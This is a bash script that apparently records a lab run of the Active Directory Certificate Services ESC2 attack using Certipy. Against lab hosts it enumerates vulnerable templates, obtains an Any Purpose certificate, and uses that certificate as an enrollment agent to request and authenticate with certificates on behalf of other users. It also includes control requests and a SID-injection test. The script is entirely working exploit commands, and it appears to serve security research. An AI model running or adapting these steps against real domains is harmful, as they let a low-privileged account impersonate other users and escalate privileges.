#!/usr/bin/env bash
# W3 ESC2 Linux transcript: Any Purpose certificate used as an enrollment agent.
set -u
LABEL="${1:-escfull}"
DC=10.0.0.10
CA=10.0.0.11
CANAME=LAB-CA01-CA
UP='alice@lab.local'
PW='P@ssw0rd-alice'
DSID='S-1-5-21-1111111111-2222222222-3333333333'
WORK="$HOME/w3/esc2-$LABEL"
rm -rf "$WORK"; mkdir -p "$WORK"; cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}
eku() {
  certipy cert -pfx "$1" -nokey -out "${1%.pfx}.crt" >/dev/null 2>&1
  echo "\$ openssl x509 -in ${1%.pfx}.crt -noout -text | sed -n '/Extended Key Usage/,+3p'"
  openssl x509 -in "${1%.pfx}.crt" -noout -text | sed -n '/Extended Key Usage/,+3p'
  echo
}

echo "### ESC2 Linux transcript, label=$LABEL, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"
echo

echo "########## 0. enumeration ##########"
run certipy find -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -vulnerable -stdout

echo "########## 1. the Any Purpose certificate ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC2-AnyPurpose -out anypurpose
eku anypurpose.pfx
run certipy auth -pfx anypurpose.pfx -dc-ip "$DC" -ns "$DC"

echo "########## 2. as an enrollment agent: on behalf of bob via the v1 User template ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -pfx anypurpose.pfx -on-behalf-of 'LAB\bob' -out bob-via-anypurpose
if [ -f bob-via-anypurpose.pfx ]; then
  eku bob-via-anypurpose.pfx
  run certipy auth -pfx bob-via-anypurpose.pfx -dc-ip "$DC" -ns "$DC"
fi

echo "########## 3. negative control: v2 target that requires an RA signature (ESC3-Target) ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC3-Target -pfx anypurpose.pfx -on-behalf-of 'LAB\carol' -out carol-v2-ra1

echo "########## 4. control: v2 target with no RA signature requirement (W3-n800-v2-ra0) ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template W3-n800-v2-ra0 -pfx anypurpose.pfx -on-behalf-of 'LAB\bob' -out bob-v2-ra0

echo "########## 5. Q7: which agent EKUs does a v1 target accept? ##########"
echo "--- 5a. agent = ESC15-V1ESS (Server Authentication only) ---"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC15-V1ESS -out serverauth-only
eku serverauth-only.pfx
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -pfx serverauth-only.pfx -on-behalf-of 'LAB\bob' -out bob-via-serverauth

echo "--- 5b. agent = a plain User certificate (Client Authentication only) ---"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -out user-clientauth
eku user-clientauth.pfx
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -pfx user-clientauth.pfx -on-behalf-of 'LAB\carol' -out carol-via-usercert

echo "########## 6. Q18: request-supplied SID on a template that builds the subject from AD ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -sid "$DSID-1104" -out user-with-sid
certipy cert -pfx user-with-sid.pfx -nokey -out user-with-sid.crt >/dev/null 2>&1
echo "\$ openssl x509 -in user-with-sid.crt -noout -text | sed -n '/Subject:/,+6p'"
openssl x509 -in user-with-sid.crt -noout -text | sed -n '/Subject:/,+6p'
echo

echo "########## files ##########"
ls -la
